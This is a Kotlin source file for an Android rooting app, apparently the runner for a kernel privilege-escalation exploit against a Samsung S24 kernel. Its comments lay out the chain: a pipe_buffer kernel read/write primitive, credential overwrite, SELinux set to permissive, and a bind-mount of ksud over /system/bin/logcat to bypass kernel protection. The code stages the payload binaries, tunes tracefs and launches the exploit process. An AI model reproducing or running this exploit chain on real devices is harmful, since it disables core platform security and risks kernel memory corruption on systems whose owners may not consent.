package com.roottimer.app

import android.content.Context
import android.os.Build
import android.os.Process
import java.io.Closeable
import java.io.File
import java.io.FileOutputStream
import java.io.IOException
import java.io.OutputStreamWriter
import java.util.concurrent.CountDownLatch
import java.util.concurrent.atomic.AtomicBoolean

/**
 * Per-run diagnostic log.  Every line is flushed and fsync'd so the last
 * stage survives a kernel panic/reboot.  The primary path is on shared
 * storage so it can be recovered without adb/root; if that is not writable
 * the service falls back to the app's external files dir and finally
 * /data/local/tmp/samtimer.
 */
private class DiagLog(file: File) : Closeable {
    val path: String = file.absolutePath
    private val out = FileOutputStream(file, true)
    private val writer = OutputStreamWriter(out, Charsets.UTF_8)

    @Synchronized
    fun line(text: String) {
        runCatching {
            writer.write(text)
            writer.write("\n")
            writer.flush()
            out.fd.sync()
        }
    }

    @Synchronized
    override fun close() {
        runCatching { writer.close() }
        runCatching { out.close() }
    }
}

/**
 * Shizuku UserService: runs the CVE-2026-98260 timer exploit as the shell user.
 *
 * Chain (all verified on the target S24 / 6.1.162-android14-11):
 *  1. stage ksud from the APK (jniLibs/libksud.so) to /data/local/tmp/samtimer/ksud
 *  2. raise the tracefs buffer (the leak needs headroom)
 *  3. run libtimer.so in "umhpipe" mode: pipe_buffer kernel r/w primitive ->
 *     cred -> SELinux permissive -> uid=0 child -> bind-mount ksud over
 *     /system/bin/logcat (KDP bypass) -> ksud late-load -> KSU_LOADED
 *  4. failed-plant zombies are made reap-safe (their posix-cpu-timer queue
 *     leftmost pointers are zeroed through the write primitive) and reaped
 *     immediately, so the exploit exits cleanly with no zombie left and
 *     nothing for init to reap later. Parking is only a last-resort fallback
 *     when a repair plant cannot land. KSU keeps root either way.
 */
class RootService(private val context: Context) : IRootService.Stub() {

    private val running = AtomicBoolean(false)
    private var diagLog: DiagLog? = null

    companion object {
        private const val WORK_DIR = "/data/local/tmp/samtimer"
        // Shared-storage first: recoverable from the Pad 7 file manager even
        // when the app process dies with the kernel.  Fallbacks are handled
        // by openDiagLog().
        private const val DIAG_LOG_PATH = "/sdcard/Download/Pad7-uke/DIAG-umhread.log"
        private const val DIAG_TIMEOUT_SEC = 300L
        // The exploit hardcodes the bind-mount source to WORK_DIR/ksud, and
        // the Samsung-patched ksud late-load expects a staged copy at
        // /data/local/tmp/.ksud-stage (it renames that file onto the same
        // /data filesystem before loading the module -- RootMyGalaxy stages
        // both paths the same way).
        private const val KSUD_STAGE_PATH = "/data/local/tmp/.ksud-stage"
        private const val TRACE_BUF = "/sys/kernel/tracing/buffer_size_kb"
        private const val INJECT_TIMEOUT_SEC = 420L
    }

    override fun isReady(): Boolean {
        val uid = Process.myUid()
        return uid == 2000 || uid == 0
    }

    /** True when the KernelSU module is live in /proc/modules (shell can read it). */
    override fun isRooted(): Boolean = try {
        java.io.File("/proc/modules").useLines { lines ->
            lines.any { it.startsWith("kernelsu ") }
        }
    } catch (_: Exception) {
        false
    }

    override fun destroy() {}

    override fun runExploit(callback: IRootCallback?) {
        if (callback == null) return
        if (!running.compareAndSet(false, true)) {
            callback.onLog("error: another run is already in progress")
            callback.onComplete(1, false)
            return
        }
        Thread({
            val ksuLoaded = java.util.concurrent.atomic.AtomicBoolean(false)
            var exitCode = 1
            try {
                exitCode = runChain(callback, ksuLoaded)
            } catch (e: Exception) {
                runCatching { callback.onLog("error: ${e.message}") }
            } finally {
                runCatching { callback.onComplete(exitCode, ksuLoaded.get()) }
                running.set(false)
            }
        }, "rt-runner").start()
    }

    private fun openDiagLog(): DiagLog? {
        val candidates = mutableListOf(
            File(DIAG_LOG_PATH),
            File("/storage/emulated/0/Download/Pad7-uke/DIAG-umhread.log")
        )
        context.getExternalFilesDir(null)?.let {
            candidates.add(File(it, "DIAG-umhread.log"))
        }
        candidates.add(File(WORK_DIR, "DIAG-umhread.log"))
        for (file in candidates) {
            try {
                file.parentFile?.mkdirs()
                return DiagLog(file)
            } catch (_: Exception) {
                // try the next location
            }
        }
        return null
    }

    private fun log(callback: IRootCallback, line: String) {
        diagLog?.line(line)
        runCatching { callback.onLog(line) }
    }

    private fun runChain(callback: IRootCallback, ksuLoaded: java.util.concurrent.atomic.AtomicBoolean): Int {
        val uid = Process.myUid()
        if (uid != 2000 && uid != 0) {
            log(callback, "error: not running as shell/root (uid=$uid)")
            return 1
        }
        log(callback, "shell context ok (uid=$uid)")

        diagLog?.close()
        diagLog = openDiagLog()
        log(callback, "==============================================")
        log(callback, "SamTimer DIAG build")
        log(callback, "time=${java.util.Date()}")
        log(callback, "model=${Build.MODEL} device=${Build.DEVICE} " +
            "release=${Build.VERSION.RELEASE} sdk=${Build.VERSION.SDK_INT}")
        log(callback, "mode=${BuildMode.EXPLOIT_MODE} auto-root=disabled")
        log(callback, "diag log=${diagLog?.path ?: "(no persistent file)"}")
        log(callback, "==============================================")

        val nativeDir = File(context.applicationInfo.nativeLibraryDir)
        val timerBin = File(nativeDir, "libtimer.so")
        val ksudSrc = File(nativeDir, "libksud.so")
        if (!timerBin.isFile) {
            log(callback, "error: exploit binary missing: ${timerBin.absolutePath}")
            return 1
        }

        // 1. workdir + ksud staging (the exploit hardcodes /data/local/tmp/samtimer/ksud)
        val workDir = File(WORK_DIR)
        if (!(workDir.isDirectory || workDir.mkdirs())) {
            log(callback, "error: cannot create $WORK_DIR")
            return 1
        }
        val ksud = File(workDir, "ksud")
        try {
            ksudSrc.copyTo(ksud, overwrite = true)
            if (!ksud.setExecutable(true, false)) {
                log(callback, "warn: chmod +x ksud failed")
            }
            log(callback, "staged ksud (${ksud.length()} bytes)")
            // Second staged copy the patched late-load looks for.
            val stage = File(KSUD_STAGE_PATH)
            try {
                ksudSrc.copyTo(stage, overwrite = true)
                stage.setExecutable(true, false)
                log(callback, "staged ksud at $KSUD_STAGE_PATH")
            } catch (e: IOException) {
                log(callback, "warn: .ksud-stage copy failed (${e.message})")
            }
        } catch (e: IOException) {
            log(callback, "warn: ksud staging failed (${e.message}); KSU load will fail")
        }

        // 1c. UMH helper: the same payload binary under the path the fake
        // usermodehelper execs (ROOT_UMH_PATH); --umh runs setksu_main.
        try {
            val uhexec = File(workDir, "uhexec")
            timerBin.copyTo(uhexec, overwrite = true)
            if (!uhexec.setExecutable(true, false)) {
                log(callback, "warn: chmod +x uhexec failed")
            }
            log(callback, "staged uhexec (${uhexec.length()} bytes)")
        } catch (e: IOException) {
            log(callback, "warn: uhexec staging failed (${e.message}); KSU load will fail")
        }

        // 2. tracefs buffer headroom (root-only write as shell is allowed here)
        runCatching {
            File(TRACE_BUF).writeText("8192\n")
            log(callback, "trace buffer set to 8192kB")
        }.onFailure {
            log(callback, "warn: trace buffer write failed (${it.message})")
        }

        // 3. Diagnostic: read-only umhread.  It validates the timer/pipe,
        // KASLR slide, physical load and wq->pwq->pool chain, then parks
        // before SELinux/UMH injection.  One attempt per boot; on panic the
        // persistent log identifies the last completed stage.  Enforce the
        // one-per-boot rule with a boot_id marker so a second tap cannot
        // rerun the plant after a non-panicking failure.
        if (BuildMode.DIAGNOSTIC) {
            val bootId = runCatching {
                File("/proc/sys/kernel/random/boot_id").readText().trim()
            }.getOrNull()
            if (!bootId.isNullOrBlank()) {
                val marker = File(workDir, ".diag-ran-$bootId")
                if (marker.exists()) {
                    log(callback, "error: diagnostic already attempted this boot; " +
                        "reboot before trying again")
                    return 5
                }
                try {
                    marker.createNewFile()
                } catch (e: IOException) {
                    log(callback, "warn: could not write diagnostic boot marker " +
                        "(${e.message}); proceeding")
                }
            }
        }

        log(callback, "starting diagnostic (${BuildMode.EXPLOIT_MODE} mode)...")
        val proc = ProcessBuilder(timerBin.absolutePath, BuildMode.EXPLOIT_MODE)
            .directory(workDir)
            .redirectErrorStream(true)
            .start()

        val parked = java.util.concurrent.atomic.AtomicBoolean(false)
        val dryReady = CountDownLatch(1)
        val reader = Thread({
            try {
                proc.inputStream.bufferedReader().useLines { lines ->
                    for (line in lines) {
                        log(callback, line)
                        if (line.contains("KSU_LOADED")) ksuLoaded.set(true)
                        if (line.contains("PARKED_AFTER_SUCCESS")) parked.set(true)
                        if (line.contains("UMH_DRY_READY")) dryReady.countDown()
                    }
                }
            } catch (_: Exception) {
            }
        }, "rt-tailer")
        reader.isDaemon = true
        reader.start()

        if (BuildMode.DIAGNOSTIC) {
            val deadline = System.currentTimeMillis() +
                java.util.concurrent.TimeUnit.SECONDS.toMillis(DIAG_TIMEOUT_SEC)
            while (System.currentTimeMillis() < deadline) {
                if (dryReady.await(
                        500,
                        java.util.concurrent.TimeUnit.MILLISECONDS
                    )
                ) {
                    log(callback, "DIAG_OK: UMH_DRY_READY; UMH NOT injected")
                    return 0
                }
                if (proc.waitFor(
                        0,
                        java.util.concurrent.TimeUnit.MILLISECONDS
                    )
                ) {
                    log(callback, "error: diagnostic exited rc=${proc.exitValue()} " +
                        "without UMH_DRY_READY")
                    return 4
                }
            }
            log(callback, "error: diagnostic timeout without UMH_DRY_READY " +
                "(${DIAG_TIMEOUT_SEC}s); process left parked")
            return 4
        }

        val finished = runCatching {
            proc.waitFor(INJECT_TIMEOUT_SEC, java.util.concurrent.TimeUnit.SECONDS)
        }.getOrDefault(false)
        if (!finished) {
            // Do NOT SIGKILL: the exploit may hold the reclaimed page; a kill
            // can panic the kernel. Leave it parked and report timeout.
            if (parked.get() || ksuLoaded.get()) {
                // Success path: the exploit drained its pools and parked as
                // the holder for failed-plant zombies (reaping those from a
                // dead parent corrupts kernel memory). It must stay alive
                // until reboot -- never force-stop it.
                log(callback, "success; exploit parked holding zombies until reboot (do not force-stop it)")
                return 0
            }
            log(callback, "error: exploit did not finish in ${INJECT_TIMEOUT_SEC}s (left running)")
            return 4
        }
        val rc = proc.exitValue()
        log(callback, "exploit finished rc=$rc")
        return rc
    }
}
